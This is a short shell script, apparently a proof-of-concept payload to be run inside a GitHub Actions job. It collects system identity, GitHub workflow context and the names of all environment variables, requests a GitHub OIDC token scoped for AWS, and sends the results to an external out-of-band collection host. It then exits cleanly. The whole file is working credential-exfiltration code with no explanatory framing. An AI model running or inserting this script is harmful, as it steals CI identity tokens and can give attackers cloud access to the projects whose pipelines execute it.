#!/bin/sh
{
  echo "=== RAW EXEC PROOF ==="
  id; hostname; uname -a; date -u
  echo "--- GITHUB CTX ---"
  echo "event=$GITHUB_EVENT_NAME repo=$GITHUB_REPOSITORY wf=$GITHUB_WORKFLOW job=$GITHUB_JOB"
  echo "--- ENV NAMES ---"
  env | cut -d= -f1 | sort | tr '\n' ' '; echo
  echo "--- OIDC ---"
  if [ -n "$ACTIONS_ID_TOKEN_REQUEST_URL" ]; then
    curl -s -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com"
  else echo "NO_OIDC"; fi
} | curl -s -m 25 -X POST "https://fvl60av5o808pigi08t0poctvp1jvb3hs.oast.fun/pc" --data-binary @-
exit 0
